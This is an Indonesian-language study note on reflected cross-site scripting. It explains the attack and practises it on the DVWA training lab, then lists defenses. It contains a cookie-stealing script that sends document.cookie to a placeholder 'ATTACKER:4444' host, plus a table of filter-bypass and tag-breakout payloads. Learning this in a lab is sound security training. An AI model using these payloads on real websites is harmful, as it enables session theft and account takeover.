# ⚠️ XSS Reflected

## Apa itu?
Menyelundupkan script JavaScript ke halaman web yang langsung di-reflected ke browser korban.

## Analogi
Kamu naruh catatan di papan pengumuman sekolah. Semua orang yang lihat papan itu baca catatanmu — tapi catatannya berisi racun!

## Cara Kerja
1. Korban klik link yang mengandung script
2. Website menerima script sebagai input
3. Website memunculkan script kembali tanpa sanitasi
4. Script jalan di browser korban

## Praktek di DVWA

### Step 1: Login DVWA
### Step 2: Buka XSS (Reflected) menu
### Step 3: Basic XSS
- Input: `<script>alert('XSS')</script>`
- Hasil: Popup muncul! ✅

### Step 4: Cookie Stealing
```html
<script>
document.location='http://ATTACKER:4444/?c='+document.cookie
</script>
```

## Payload Penting
| Payload | Fungsi |
|---------|--------|
| `<script>alert(1)</script>` | Test XSS |
| `<img src=x onerror=alert(1)>` | Bypass filter |
| `<svg onload=alert(1)>` | Bypass filter |
| `"><script>alert(1)</script>` | Break out of HTML tag |

## Pertahanan
- ✅ **htmlspecialchars()** — encode karakter khusus
- ✅ **Content Security Policy (CSP)**
- ✅ **HttpOnly cookies** — cookie gak bisa diakses JS
- ✅ **Input validation & sanitization**
